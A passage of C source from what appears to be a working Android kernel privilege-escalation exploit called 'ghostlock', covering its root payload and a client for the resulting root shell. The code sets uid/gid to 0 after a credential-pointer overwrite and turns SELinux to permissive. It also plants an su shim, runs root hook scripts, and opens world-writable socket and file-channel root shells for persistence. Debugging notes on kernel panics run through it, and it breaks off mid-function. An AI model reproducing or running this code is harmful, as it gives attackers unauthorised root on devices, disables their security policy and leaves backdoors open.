static void gl_install_sigsys_tolerance(void) {
  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_sigaction = gl_sigsys_handler;
  sa.sa_flags = SA_SIGINFO;
  sigemptyset(&sa.sa_mask);
  (void)sigaction(SIGSYS, &sa, NULL);
}

/* Read the *objective* uid of the calling task, i.e. task->real_cred->uid.
 *
 * getuid()/getresuid() cannot see real_cred: sys_getuid() and sys_getresuid()
 * both read current_cred() == current->cred (confirmed against v5.15
 * include/linux/cred.h and kernel/sys.c).  /proc/self/status does: its
 * "Uid:" line is printed by task_state() from get_task_cred() ->
 * __task_cred() -> (task)->real_cred (fs/proc/array.c, v5.15).
 *
 * Returns -1 if the file cannot be read or parsed. */
static long read_realcred_uid(void) {
  int fd = open("/proc/self/status", O_RDONLY);
  if (fd < 0) return -1;
  char buf[2048];
  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  close(fd);
  if (n <= 0) return -1;
  buf[n] = 0;
  char *p = strstr(buf, "\nUid:");
  if (!p) return -1;
  p += 5;
  while (*p == ' ' || *p == '\t') p++;
  long v = 0;
  int any = 0;
  while (*p >= '0' && *p <= '9') { v = v * 10 + (*p - '0'); p++; any = 1; }
  return any ? v : -1;
}

static void child_root_payload(void) {
  /* Detach from the caller's session/process group -- HERE, not at the top of
   * the chain.
   *
   * Why it is needed at all: when the chain is launched from an app and
   * system_server crashes during W2 ("AssertionError: cork underflow:
   * cache_key.package_info", PropertyInvalidatedCache.java:1183), the framework
   * kills the app -- and killing an app kills its whole PROCESS GROUP, which
   * takes the payload, the root listener and the victim child with it.  The
   * result looked like a completed chain whose published /data/local/tmp/su was
   * a socket with no listener one minute later.
   *
   * Why it is NOT at the top of the chain: measured 2026-09-30 with gl_dace109,
   * detaching the whole exploit made it die silently in the middle of the first
   * spray ("early collision screen 15/3 at 37%", then nothing, no panic, no
   * tombstone, app and system_server both still alive).  The chain has to keep
   * whatever process-group/session relationship it has always had; only the
   * payload needs to outlive the app that started it. */
  setsid();

  /* ---- START THE PAGE-OWNERSHIP WITNESS WORKER ---------------------------
   * Exactly here, because this is the first point at which the child is
   * definitely privileged (gl_is_privileged() gates the whole call), and a fork
   * of the rooted leader inherits BOTH the init_cred capabilities and the
   * MAP_SHARED witness page.  A pthread could not do this job: a thread has its
   * own cred and the swap only rewrote the leader's, so /proc/kpageflags would
   * still be EACCES there (the same per-task trap the beacon fell into).
   * Guarded so repeated entries cannot stack up workers. */
  if (g_wit && !g_wit->worker_pid) {
    pid_t w = fork();
    if (w == 0) {
      witness_worker_loop();       /* never returns */
      _exit(0);
    }
    if (w > 0) {
      g_wit->worker_pid = (int32_t)w;
      pr_info("witness: worker forked pid=%d (reads /proc/kpageflags as root)\n",
              (int)w);
    } else {
      pr_warning("witness: worker fork failed errno=%d\n", errno);
    }
  }

  /* ---- WAIT FOR THE CRED PAIR TO CLOSE *BEFORE* TOUCHING IT -------------
   * kernel/cred.c:459 is BUG_ON(task->cred != old) inside commit_creds(), so
   * any credential commit while task->cred and task->real_cred disagree takes
   * the kernel down.  The parent writes those two slots as TWO SEPARATE shots
   * (cred at +0x798, then real_cred at +0x790), and this payload is woken by
   * the FIRST one -- measured 2026-10-02 21:4x: the child fired the moment the
   * cred shot landed, normalised (setresgid/setresuid -> commit_creds) while
   * real_cred was still the original, and the device panicked at
   * commit_creds+0x47c with "kernel BUG at kernel/cred.c:459".
   *
   * The two slots are individually readable from userspace:
   *   getuid()                   -> task->cred      (current_cred())
   *   /proc/self/status "Uid:"   -> task->real_cred (get_task_cred())
   * so "the pair is closed" is exactly "those two agree".  Before any swap they
   * agree trivially (both 2000); after the first shot they disagree; after the
   * second they agree again (both point at the same clobbered init_cred) -- and
   * that is the only moment a credential commit is safe.
   *
   * DO NOT use getresuid() here: sys_getresuid() reads current_cred() as well,
   * so its ruid is identical to getuid() and such a check never waits for
   * anything.  Measured 2026-10-02 21:5x (gl148/gl150): the payload ran
   * straight through and the kernel still BUG'd at commit_creds+0x47c. */
  /* Default 1 = "assume the pair closed" (the pre-existing behaviour for the
   * rc<0 / unreadable branch).  Cleared to 0 only when we proceed because the
   * kernel-side W2b repair already made getuid() read 0 while task->real_cred is
   * still the original cred -- in that state commit_creds() would BUG, so the
   * userspace normalisation below must be skipped (see its guard). */
  int gl_pair_closed_ok = 1;
  {
    int waited = 0;
    long rc = read_realcred_uid();
    if (rc < 0) {
      /* Cannot read the objective cred: fall back to giving the parent time to
       * finish both shots before we touch anything. */
      const char *d = getenv("GHOSTLOCK_PAYLOAD_DELAY");
      int secs = (d && *d) ? atoi(d) : 8;
      if (secs < 0) secs = 0;
      if (secs > 60) secs = 60;
      pr_warning("cannot read /proc/self/status; delaying %ds before committing credentials\n",
                 secs);
      for (int i = 0; i < secs; i++) sleep(1);
    } else {
      /* GHOSTLOCK_PAIR_WAIT=<n> hundred-ms ticks, default 450 (45s).
       *
       * The parent needs a FULL extra stage for the second store -- owner-pool
       * rebuild + perf leak + heap spray + route.  Measured 2026-10-03 01:38:
       * cred route won at T+11.17s, the second (fresh page) store landed at
       * T+15.87s, i.e. 4.7s later.  The old 15s budget (150 ticks) sits inside
       * the noise of that, and expiring it kills the WHOLE run: the child
       * _exit(3)s, the parent can then never verify again (nobody services the
       * uid pipe), the pair never closes, and the log ends at "W2 failed after
       * 15 rounds" -- measured gl159 and fire16, where every route had won. */
      int budget = 450;
      {
        const char *e = getenv("GHOSTLOCK_PAIR_WAIT");
        if (e && *e) { int n = atoi(e); if (n >= 10 && n <= 3000) budget = n; }
      }
      for (;;) {
        long cu = (long)getuid();           /* task->cred      */
        rc = read_realcred_uid();           /* task->real_cred */
        if (rc < 0 || cu == rc) break;      /* closed (or unreadable) */
        /* UPSTREAM-ALIGNED EARLY-OUT (2026-10-10, round140).
         *
         * W2b now also zeroes init_cred+4 (uid), so getuid() can read 0 while
         * task->real_cred is STILL the original cred -- which is exactly the app
         * route's state, because the port's second (real_cred) store is a
         * separate reclaim lottery and misses there.  The pair-close wait exists
         * solely so that a userspace credential COMMIT is safe
         * (commit_creds: BUG_ON(task->cred != old), real_cred = old); if the uid
         * is already 0 via the kernel repair, no commit is needed at all, so
         * "uid reads 0" is a valid terminal condition.  Upstream never writes
         * real_cred and never commits in the app flow either.  Set the flag so
         * the normalisation block below is skipped (a commit here would BUG). */
        if (cu == 0) { gl_pair_closed_ok = 0; break; }
        if (waited >= budget) {
          /* The second shot never landed.  Committing credentials here would
           * BUG the kernel (cred != real_cred), so fail safe and leave the pair
           * alone: the parent reports W2 failure and the device gets a reboot,
           * which is far better than a kernel panic. */
          pr_warning("cred pair never closed (cred=%ld real=%ld) -- refusing to commit "
                     "credentials (that would BUG kernel/cred.c:459)\n", cu, rc);
          _exit(3);
        }
        usleep(100000);
        waited++;
      }
      if (waited) pr_info("waited %d00ms for the cred pair (cred/real_cred now match)\n", waited);
    }
  }

  /* Normalise the credential in USERSPACE.
   *
   * The W2 store also lands 8 bytes on the head of the cred it swaps in, so
   * after a successful chain the task reads back as
   *   real uid/gid = 0xFFFFFF80, effective = 0, and getuid() != 0.
   * That is good enough for the kernel (CAP_SYS_ADMIN et al. are the full
   * init_cred set) but it is not good enough to hand to a shell: measured
   * 2026-09-30, `/system/bin/sh` exec'd from here mapped and then died --
   * dmesg showed `execute/map` audited on /system/bin/sh from
   * scontext=u:r:kernel:s0 and then `crash_dump32 ptrace u:r:kernel:s0`, and
   * /data/local/tmp/su was a socket with no working shell behind it.
   * We hold CAP_SETUID/CAP_SETGID, so setresuid()/setresgid() fix it with no
   * further kernel write. */
  if (gl_pair_closed_ok && (getuid() != 0 || getgid() != 0)) {
    /* setresgid is trapped by the app-domain seccomp filter (see the handler
     * above); setresuid is allowed.  Install tolerance first, then normalise. */
    gl_install_sigsys_tolerance();
    syscall(__NR_setgroups, 0, NULL);
    setresgid(0, 0, 0);
    setresuid(0, 0, 0);
    /* FALLBACK GID SETTERS -- the comment above this stage has said since
     * 2026-10-03 that "setregid(143), setgid(144) or setfsgid(152) would each
     * be a one-line fix, and nothing in the tree has ever probed for them".
     * setresgid(149) and setgroups(159) are TRAPPED by the app-domain seccomp
     * filter (tolerated, but they do not take effect), which is why the child
     * keeps reporting a garbage gid (measured 2026-10-04: uid=0 gid=1313614744
     * on a rooted child) and why the root channel then refuses every client.
     * Each of these is a distinct syscall number, so the filter may allow one of
     * them; try them in order and log which one worked.  Nothing here changes
     * kernel state that the route depends on. */
    if (getgid() != 0) {
      syscall(143, 0, 0);          /* setregid(0,0) */
      if (getgid() != 0) syscall(144, 0);   /* setgid(0) */
      if (getgid() != 0) syscall(152, 0);   /* setfsgid(0) */
      if (getgid() == 0) pr_success("payload gid normalised via fallback setter\n");
    }
    if (getuid() != 0 || getgid() != 0) {
      pr_warning("payload could not normalise creds: uid=%d gid=%d\n",
                 (int)getuid(), (int)getgid());
    } else {
      pr_success("payload creds normalised to uid=0 gid=0\n");
    }
  }

  unsigned bits = 0;
  int last_errno = 0;

  /* WAIT FOR THE PAIR TO CLOSE.
   *
   * The two pointers must end up EQUAL: commit_creds() has
   * BUG_ON(task->cred != old) with old = real_cred, so a task whose cred and
   * real_cred are still different panics the kernel on its next credential
   * commit -- which is exactly what killed the last run ("[GLROOT] payload:
   * doors open" then an oops at commit_creds+0x47c).
   *
   * This payload fires the moment the FIRST of the pair lands (getuid()==0),
   * i.e. while the parent is still setting up the second store.  Give the
   * parent time to finish before touching anything. */
  {
    const char *d = getenv("GHOSTLOCK_PAYLOAD_DELAY");
    int secs = (d && *d) ? atoi(d) : 6;
    if (secs < 0) secs = 0;
    if (secs > 60) secs = 60;
    for (int i = 0; i < secs; i++) sleep(1);
  }

  if (getuid() == 0 || geteuid() == 0) bits |= 1;

  /* Canary on the one sink an enforcing kernel-domain task may still use. */
  {
    int k = open("/dev/kmsg", O_WRONLY);
    if (k >= 0) {
      const char *m = "GLROOT payload entered\n";
      ssize_t w = write(k, m, strlen(m));
      (void)w;
      close(k);
    }
  }

  /* 1. permissive first: everything below needs working descriptors. */
  {
    int ef = open("/sys/fs/selinux/enforce", O_WRONLY);
    if (ef >= 0) {
      bits |= 2;
      ssize_t w = write(ef, "0", 1);
      if (w == 1) bits |= 4;
      else last_errno = errno;
      close(ef);
    } else {
      last_errno = errno;
    }
  }

  /* 2. census straight from /proc, no fork/exec (exec may be denied). */
  {
    char b[512];
    int fd = open("/proc/self/status", O_RDONLY);
    if (fd >= 0) {
      ssize_t n = read(fd, b, sizeof b - 1);
      close(fd);
      if (n > 0) {
        b[n] = 0;
        char *p = strstr(b, "CapEff:");
        if (p) {
          char *nl = strchr(p, '\n');
          if (nl) *nl = 0;
          int k = open("/dev/kmsg", O_WRONLY);
          if (k >= 0) {
            ssize_t w = write(k, p, strlen(p));
            (void)w;
            const char *u = strstr(b, "Uid:");
            if (u) {
              char *ul = strchr(u, '\n');
              if (ul) *ul = 0;
              w = write(k, "\n", 1);
              (void)w;
              w = write(k, u, strlen(u));
              (void)w;
            }
            close(k);
          }
        }
      }
    }
  }

  /* 3. files, hook, listener -- each one is a bit, so partial success shows. */
  {
    /* Clear anything an earlier run left behind FIRST: those artefacts are only
     * valid while their own listener lives, and we are about to publish ours.
     * Still permissive here, so this can also remove an unlabelled leftover. */
    int gone = gl_purge_artifacts(g_home_dir);
    if (gone) pr_info("purge: %d artifact(s) from an earlier run removed\n", gone);
    char info[384];
    snprintf(info, sizeof info,
             "pid=%d uid=%u euid=%u gid=%u\n/bits/bit0=root bit1=enforce-open "
             "bit2=enforce-write\n",
             (int)getpid(), (unsigned)getuid(), (unsigned)geteuid(),
             (unsigned)getgid());
    if (gl_write_file(g_info_path, info, 0644)) bits |= 8;
    {
      /* Point the shim at the binary that is ACTUALLY running (its own
       * /proc/self/exe), not at a hard-coded name: the runner gets pushed
       * under whatever name the operator chose (gl94, gl95, ...) and a stale
       * path would silently talk to an older build. */
      char self[256];
      snprintf(self, sizeof self, "%s/gl", g_home_dir);
      ssize_t n = readlink("/proc/self/exe", self, sizeof self - 1);
      if (n > 0) self[n] = 0;
      char shim[1024];
      snprintf(shim, sizeof shim, GL_SU_SHIM_BODY, self);
      if (gl_write_file(g_su_path, shim, 0755)) bits |= 16;
    }
  }
  {
    /* THE TAKEOVER SEAM.  A root manager (Magisk / KernelSU module, or the
     * operator) drops one of these scripts and it is executed AS ROOT at
     * injection time -- that is how something else takes over `su` control
     * instead of us: point /data/local/tmp/su wherever it wants, start its own
     * daemon, install its own policy, ...  We only guarantee the hook runs with
     * uid 0 and a permissive policy already in place.
     * (The earlier revision merely recorded which hook it had found and never
     * ran it -- caught by testing with a hook in place.) */
    /* The first two are the operator/Magisk seams (read-only lookups, so
     * shell_data_file and /data/adb are both fine here); the third is the
     * caller's own directory, which is the only one an app can write. */
    const char *hooks[4] = { "/data/local/tmp/glroot.hook.sh",
                             "/data/adb/glroot.hook.sh",
                             g_hook_path, NULL };
    for (int i = 0; hooks[i]; i++) {
      if (access(hooks[i], R_OK) == 0) {
        if (gl_write_file(g_pwned_path, hooks[i], 0644))
          bits |= 64;
        gl_run(hooks[i]);
        break;
      }
    }
  }
  {
    int srv = socket(AF_UNIX, SOCK_STREAM, 0);
    if (srv >= 0) {
      struct sockaddr_un sa;
      memset(&sa, 0, sizeof sa);
      sa.sun_family = AF_UNIX;
      snprintf(sa.sun_path, sizeof sa.sun_path, "%s", GL_ROOT_SOCK);
      unlink(sa.sun_path);
      if (bind(srv, (struct sockaddr *)&sa, sizeof sa) == 0) {
        chmod(sa.sun_path, 0666);
        if (listen(srv, 8) == 0) {
          bits |= 32;
          pid_t p = fork();
          if (p == 0) gl_root_shell_server(srv);
        }
      } else {
        last_errno = errno;
      }
      if (!(bits & 32)) close(srv);
    } else {
      last_errno = errno;
    }
  }

  /* 2b. THE FILE CHANNEL -- the only root door that survives enforcing.
   *
   * glroot.sock above is kept for the permissive case, but the shell domain
   * cannot connect to it once enforcing is back (see gl_file_channel_loop: the
   * policy grants shell_data_file FILE access, never SOCK_FILE, and that check
   * is on the socket file itself, independent of the listener).  Measured
   * 2026-10-03 02:46 (gl164): the socket bound, su and glroot.info appeared,
   * the chain was complete -- and `su -c id` still came back "Permission
   * denied" because of that one AVC.  This door costs a 50 ms poll and works
   * with enforcing on. */
  {
    chmod(g_home_dir, 0777);
    gl_start_file_channel(g_home_dir);
  }

  /* 3b. If GHOSTLOCK_HOME is somewhere only this uid can reach (an app's
   * filesDir), also publish the doors where a shell can: see gl_publish_doors. */
  {
    const char *pub = getenv("GHOSTLOCK_PUBLISH_DIR");
    if (pub && *pub && strcmp(pub, g_home_dir) != 0) gl_publish_doors(pub);
  }

  /* 4. prove it on the inherited descriptors, then hand over to a shell. */
  {
    const char *m = "[GLROOT] payload: doors open\n";
    ssize_t w = write(1, m, strlen(m));
    (void)w;
  }
  /* THE FINAL exec IS NOT FREE.
   *
   * Measured 2026-10-12 01:2x (gl232, LOCK_MM + WITNESS_GATE=0 + MAX_ATTEMPTS=1):
   * the child reached this line with the doors ALREADY published --
   * dmesg shows `GLROOT payload entered`, then `glroot.info` created, then
   * `glroot.sock` created (`tclass=sock_file`) -- and the exec itself took the
   * machine down:
   *     kernel BUG at kernel/cred.c:459!
   *     Comm: sh   pc : commit_creds+0x47c/0x4e4
   *     Call trace: commit_creds <- begin_new_exec <- __arm64_sys_execve
   * i.e. execve() recommits credentials, and commit_creds() asserts
   * `task->cred == task->real_cred` (kernel/cred.c:459) -- a pair this chain
   * only ever agrees on by construction, not by contract.  Same root cause as
   * the historical 2026-09-30 note ("/system/bin/sh exec'd from here mapped and
   * then died").
   *
   * GHOSTLOCK_SKIP_FINAL_EXEC=1 keeps every door (socket listener, file
   * channel, su, glroot.info) and simply does not exec, so the kernel is not
   * asked to recommit a credential pair it never promised to close.
   * Off by default: the exec is upstream's shape. */
  {
    const char *sk = getenv("GHOSTLOCK_SKIP_FINAL_EXEC");
    if (!(sk && *sk && strcmp(sk, "0") != 0)) {
      execl("/system/bin/sh", "sh", "-c",
            "echo [GLROOT] shell up; id; echo -n enforce=; getenforce; "
            "ls -l /data/local/tmp/glroot.sock",
            (char *)NULL);
      last_errno = errno;
    }
  }
  /* Exit codes are 8 bits and the bitmap already uses all of them, so the
   * errno goes to kmsg where it is readable if that sink works at all. */
  {
    int k = open("/dev/kmsg", O_WRONLY);
    if (k >= 0) {
      char kb[96];
      int kn = snprintf(kb, sizeof kb, "GLROOT exec failed errno=%d bits=0x%x\n",
                        last_errno, bits | 128);
      if (kn > 0) { ssize_t w = write(k, kb, (size_t)kn); (void)w; }
      close(k);
    }
  }
  _exit((int)((bits | 128) & 0xff));
}
/* Host-side counterpart: `gl --connect [-c CMD]` relays this process' stdio to
 * the rooted listener.  Used by /data/local/tmp/su, and directly by an operator
 * (or a root manager) that wants a root shell without re-running the exploit. */
/* Is a payload listener still alive for this home directory?
 *
 * The listener takes an exclusive flock on <home>/.gllive and holds it for its
 * whole life.  If WE can take that lock, nobody holds it: the payload is gone
 * (reboot, SIGKILL, or a chain that never reached the listener).  The kernel
 * releases the lock on process death, so this needs no heartbeat, no timeout
 * and no PID-reuse guesswork.  Second, independent signal: the pid written to
 * .glpid must still exist. */
static int gl_channel_is_live(const char *dir) {
  char live[400], pidp[400];
  snprintf(live, sizeof live, "%s/.gllive", dir);
  snprintf(pidp, sizeof pidp, "%s/.glpid", dir);

  int lf = open(live, O_RDWR);
  if (lf < 0) return 0;                    /* no marker, or not reachable */
  int free_now = (flock(lf, LOCK_EX | LOCK_NB) == 0);
  close(lf);                               /* either way, do not stay the owner */
  if (free_now) return 0;                  /* lock was free: no listener */

  char b[64] = {0};
  int pf = open(pidp, O_RDONLY);
  if (pf >= 0) {
    ssize_t n = read(pf, b, sizeof b - 1);
    close(pf);
    if (n > 0) {
      long pid = strtol(b, NULL, 10);
      if (pid > 1) {
        char pp[64];
        struct stat st;
        snprintf(pp, sizeof pp, "/proc/%ld", pid);
        if (stat(pp, &st) != 0) return 0;
      }
    }
  }
  return 1;
}

static int gl_connect_main(int argc, char **argv) {
  const char *path = getenv("GHOSTLOCK_ROOT_SOCK");
  if (!path || !*path) path = GL_ROOT_SOCK;

  /* Refuse EARLY and clean up after ourselves.  A `su` whose listener is gone
   * is worse than no `su`: the operator only discovers it when the command
   * fails.  So: check liveness, and if it is gone, remove the artefacts (su,
   * glroot.info, the channel files) and say so plainly. */
  if (!gl_channel_is_live(g_home_dir)) {
    int gone = gl_purge_artifacts(g_home_dir);
    fprintf(stderr, "gl: no live root channel in %s -- the payload listener is "
                    "not running (reboot, SIGKILL, or a chain that never "
                    "completed)\n", g_home_dir);
    fprintf(stderr, "gl: removed %d stale artifact(s); re-run the exploit to get "
                    "a working su\n", gone);
    return 3;
  }

  int fd = socket(AF_UNIX, SOCK_STREAM, 0);
  if (fd < 0) { fprintf(stderr, "gl: socket: %s\n", strerror(errno)); return 1; }
  struct sockaddr_un sa;
  memset(&sa, 0, sizeof sa);
  sa.sun_family = AF_UNIX;
  snprintf(sa.sun_path, sizeof sa.sun_path, "%s", path);
  if (connect(fd, (struct sockaddr *)&sa, sizeof sa) < 0) {
    /* The socket is unreachable while enforcing (see gl_file_client's comment
     * for the AVC): fall through to the file channel, which the shell domain is
     * allowed to use because it only touches the FILE class. */
    int e = errno;
    close(fd);
    const char *cmd0 = NULL;
    for (int i = 1; i + 1 < argc; i++)
      if (strcmp(argv[i], "-c") == 0) { cmd0 = argv[i + 1]; break; }
    fprintf(stderr, "gl: socket %s: %s -- using the file channel\n",
            path, strerror(e));
    return gl_file_client(g_home_dir, cmd0, cmd0 == NULL);
  }
  const char *cmd = NULL;
  for (int i = 1; i + 1 < argc; i++) {
    if (strcmp(argv[i], "-c") == 0) { cmd = argv[i + 1]; break; }
  }

  /* Handshake: ONE byte tells the listener which shell to hand us.
   *   'E' -> plain `sh` on the socket.  `su -c '...'` uses this: a pty would
   *          echo the command back and there is no prompt to want.
   *   'I' -> pty + `sh -i`.  `su` and `su -i` use this, and only with a pty do
   *          we get a prompt and job control instead of toybox's
   *            "sh: can't find tty fd" / "won't have full job control". */
  char mode = cmd ? 'E' : 'I';
  if (write(fd, &mode, 1) != 1) {
    fprintf(stderr, "gl: handshake: %s\n", strerror(errno));
    return 3;
  }

  if (cmd) {
    char line[4096];
    int n = snprintf(line, sizeof line, "%s\nexit\n", cmd);
    if (n > 0) { ssize_t w = write(fd, line, (size_t)n); (void)w; }
  }

  /* Interactive: take the caller's terminal out of canonical+echo mode.  The
   * pty on the far side is the real terminal now -- its echo has to be the only
   * echo, and Ctrl-C / Ctrl-D have to travel as bytes.  Restored on the way
   * out, including after a panic-free disconnect. */
  struct termios saved;
  int raw = 0;
  if (!cmd && isatty(STDIN_FILENO) && tcgetattr(STDIN_FILENO, &saved) == 0) {
    struct termios t = saved;
    cfmakeraw(&t);
    raw = (tcsetattr(STDIN_FILENO, TCSANOW, &t) == 0);
    if (raw)
      fprintf(stderr, "--- ghostlock root shell (pty) --- type exit or Ctrl-D "
                      "to leave\n");
  }

  struct pollfd pfd[2];
  pfd[0].fd = fd;
  pfd[0].events = POLLIN;
  pfd[1].fd = STDIN_FILENO;
  pfd[1].events = POLLIN;
  for (;;) {
    if (poll(pfd, 2, -1) < 0) {
      if (errno == EINTR) continue;
      break;
    }
    if (pfd[0].revents & (POLLIN | POLLHUP)) {
      char b[4096];
      ssize_t n = read(fd, b, sizeof b);
      if (n <= 0) break;
      ssize_t off = 0;
      while (off < n) {
        ssize_t k = write(STDOUT_FILENO, b + off, (size_t)(n - off));
        if (k <= 0) break;
        off += k;
      }
    }
    if (pfd[1].revents & (POLLIN | POLLHUP)) {
      char b[4096];
      ssize_t n = read(STDIN_FILENO, b, sizeof b);
      if (n <= 0) { shutdown(fd, SHUT_WR); pfd[1].fd = -1; continue; }
      ssize_t off = 0;
      while (off < n) {
        ssize_t k = write(fd, b + off, (size_t)(n - off));
        if (k <= 0) break;
        off += k;
      }
    }
  }
  if (raw) {
    tcsetattr(STDIN_FILENO, TCSANOW, &saved);
    fprintf(stderr, "--- ghostlock: terminal restored ---\n");
  }
  return 0;
}

static volatile int g_oracle_ticks;
static int g_tick_log;   /* GHOSTLOCK_TICK_LOG=1, cached before the handler */
static void child_exit_on_alarm(int sig) {
  (void)sig;
  /* Tick forensics.  The payload is launched from THIS handler, and when it
   * does not get launched there is otherwise no evidence of what the child
   * actually saw (2026-10-01: a run showed "child is root!", a clean exit code
   * 0, and never a single GLROOT line -- leaving nothing to reason from).
   * Writes are async-signal-safe (open/write only). */
  if (g_tick_log) {
    static volatile int tick;
    int t = ++tick;
    /* ONLY the first three ticks.  Measured 2026-10-01: logging every 5 s put
     * an open()+write() (+ f2fs writeback) inside the W2 route window and the
     * run panicked at the walk site -- the same self-inflicted churn the
     * uid_beacon comment warns about.  Three tiny writes happen seconds before
     * the route and are enough to answer "did the tick fire, and what did it
     * see". */
    if (t <= 3) {
      char path[320];
      snprintf(path, sizeof path, "%s/.gl_ticks.log", g_home_dir);
      int fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0666);
      if (fd >= 0) {
        char b[160];
        int n = snprintf(b, sizeof b,
                         "tick=%d uid=%u euid=%u priv=%d ticksleft=%d\n",
                         t, (unsigned)getuid(), (unsigned)geteuid(),
                         gl_is_privileged(), (int)g_oracle_ticks);
        if (n > 0) { ssize_t w = write(fd, b, (size_t)n); (void)w; }
        close(fd);
      }
    }
  }
  if (gl_is_privileged()) child_root_payload();  /* never returns on success */
  if (--g_oracle_ticks <= 0) _exit(99);
  alarm(1);
}

static void child_main(struct child_pipes *p) {
  /* Survivability first: the child inherits the caller's seccomp filter, and
   * child_exit_on_alarm() calls child_root_payload() the moment its 1 s tick
   * sees the cred swap land -- which is where setresgid() (trapped in the
   * untrusted_app domain, see gl_install_sigsys_tolerance) used to kill it.
   * The parent only saw "ORACLE child exit ... sig=31" and then
   * "W2 failed after 15 rounds", which reads like a failed write and is not. */
  gl_install_sigsys_tolerance();
  close(p->task_r); close(p->cmd_w); close(p->uid_r);
  setpgid(0, 0);  /* own group; the parent kills the whole tree on timeout */
  fcntl(p->uid_w, F_SETFD, FD_CLOEXEC);  /* keep the probe pipe out of the
                                          * root shell / ksud chain */
  prctl(PR_SET_NAME, "ghostleaf_0123456789");
  {
    const char *e = getenv("GHOSTLOCK_CHILD_EXIT_SECS");
    int secs = (e && *e) ? atoi(e) : 0;
    g_tick_log = getenv("GHOSTLOCK_TICK_LOG") != NULL;
    if (secs > 0 && secs <= 300) {
      g_oracle_ticks = secs;
      /* SA_RESTART matters: without it the sampling alarm interrupts the
       * child's blocking read() on the command pipe, the loop exits, and the
       * child leaves through its own non-root path (_exit(1)) -- which is
       * exactly the misleading code 1 we kept reading. */
      {
        struct sigaction sa;
        memset(&sa, 0, sizeof sa);
        sa.sa_handler = child_exit_on_alarm;
        sa.sa_flags = SA_RESTART;
        sigemptyset(&sa.sa_mask);
        (void)sigaction(SIGALRM, &sa, NULL);
      }
      alarm(1);
    }
  }
  /* a real leak reproduces, a fluke vote winner does not. w2 writes to
   * this address, so two runs must agree or the leak is discarded. */
  /* Accept ONE plausible leak, do not demand two identical ones.
   *
   * The old rule discarded the whole leak when two passes disagreed, and the
   * parent then burned a whole chain round ("perf leak did not reproduce").  A
   * disagreement is normal here -- the vote picks the modal register value and
   * that mode can shift between passes -- so the discard turned a usable leak
   * into a lost round.  The real filter is the parent's plausibility gate
   * (child_task must be >=512 MB above init_task's linear alias, main.c:4952),
   * which refuses a bogus address cleanly.  So: take the last plausible value
   * and let the gate decide. */
  uintptr_t my_task = perf_find_task();
  if (my_task) {
    uintptr_t again = perf_find_task();
    if (again) my_task = again;   /* prefer the fresher sample */
  }
  write(p->task_w, &my_task, sizeof(my_task));
  close(p->task_w);
  if (!my_task) {
    /* With the exit-code oracle armed the child must NOT bail here: this
     * leak-consistency check has nothing to do with the write, and it
     * fires in well under a second -- long before the alarm -- so it used
     * to mask the only oracle that survives a kernel-domain swap. */
    if (!getenv("GHOSTLOCK_CHILD_EXIT_SECS")) _exit(1);
  }
  /* Root watchdog: works without permissive and without a parent poke. */
  pthread_t wd_tid;
  if (pthread_create(&wd_tid, NULL, root_watchdog, p) == 0)
    pthread_detach(wd_tid);
  /* Start the beacon before the command loop so the very first sample is
   * taken pre-swap and every later one tracks the live cred. */
  pthread_t beacon_tid;
  if (pthread_create(&beacon_tid, NULL, uid_beacon, NULL) == 0)
    pthread_detach(beacon_tid);
  char cmd;
  while (read(p->cmd_r, &cmd, 1) == 1) {
    if (cmd == 'C') { uint32_t uid = getuid(); write(p->uid_w, &uid, sizeof(uid)); }
    else if (cmd == 'F') {
      /* Forked finit_module probe after W3 cleared TIF_SECCOMP and
       * seccomp.mode: mode==2 re-arms TIF_SECCOMP on fork (probe hits the
       * filter); mode==0 lets it run filter-free to a normal errno. Forked
       * so SIGSYS costs only this. */
      uint32_t code = 0xffffffff;
      int probe_pipe[2];
      if (pipe(probe_pipe) == 0) {
        pid_t probe = fork();
        if (probe == 0) {
          close(probe_pipe[0]);
          /* Forked probe: keep default SIGSYS so the filter kills it. */
          signal(SIGSYS, SIG_DFL);
          errno = 0;
          long r = syscall(__NR_finit_module, 0, 0, 0);
          uint32_t out = (r == 0) ? 0 : (uint32_t)errno;
          ssize_t nw = write(probe_pipe[1], &out, sizeof(out));
          (void)nw;
          _exit(0);
        }
        close(probe_pipe[1]);
        int st = 0;
        if (waitpid(probe, &st, 0) == probe && WIFEXITED(st)) {
          ssize_t nr = read(probe_pipe[0], &code, sizeof(code));
          if (nr != (ssize_t)sizeof(code)) code = 0xfffffffe;
        } else {
          code = 0xfffffffd; /* probe killed by a signal (SIGSYS) */
        }
        close(probe_pipe[0]);
      }
      write(p->uid_w, &code, sizeof(code));
    }
    else if (cmd == 'M') {
      /* Report comm length + first byte to tell which side a leaf=1 write
       * landed: comm "ghostleaf_012345" zeroed at [target] reads len 0, at
       * [target+8] len 8, untouched len 15. */
      char comm[24] = {0};
      FILE *cf = fopen("/proc/self/comm", "r");
      if (cf) {
        size_t n = fread(comm, 1, sizeof(comm) - 1, cf);
        (void)n;
        fclose(cf);
      }
      size_t len = strlen(comm);
      while (len > 0 && comm[len - 1] == '\n') {
        comm[len - 1] = 0;
        len--;
      }
      uint32_t report =
        ((uint32_t)len << 8) | (uint32_t)(unsigned char)comm[0];
      write(p->uid_w, &report, sizeof(report));
    }
    else if (cmd == 'P' || (cmd == 'X' && getuid() == 0)) {
      /* w2 rooted this task; park */
      close(p->cmd_r);
      close(p->uid_w);
      park_rooted_child();
    }
    else if (cmd == 'G') break;
    /* X retires a task w2 rooted without starting the root script. a rooted
     * exit drops the init_cred ref w2 never took, so it parks above. */
    else if (cmd == 'X') {
      /* The poison command exits unconditionally.  While the exit-code
       * oracle is armed that would end the child before it ever samples
       * its uid, so ignore it then. */
      if (!getenv("GHOSTLOCK_CHILD_EXIT_SECS")) _exit(1);
    }
  }
  close(p->cmd_r);
  /* Never exit with a bare 1: the exit status is the one channel that reaches
   * the parent no matter which SELinux domain this task ended up in. */
  if (getuid() != 0) { close(p->uid_w); _exit(99); }
  /* Don't leak app-side fds into the root shell chain: ksud/zygisk
   * daemons must not keep their write ends open. */
  for (int fd = 3; fd < 1024; fd++) {
    int fl = fcntl(fd, F_GETFD);
    if (fl >= 0) fcntl(fd, F_SETFD, fl | FD_CLOEXEC);
  }
  /* the script appends to this path, a leftover reads as this run's result */
  unlink(g_ksu_log_path);
  pid_t worker = fork();
  if (worker == 0) {
    /* Detach into a brand-new session: the independent root shell owns the
     * whole chain (ksud late-load + module watch) and must survive the
     * exploit parent killing this group on timeout. */
    if (setsid() < 0) _exit(1);
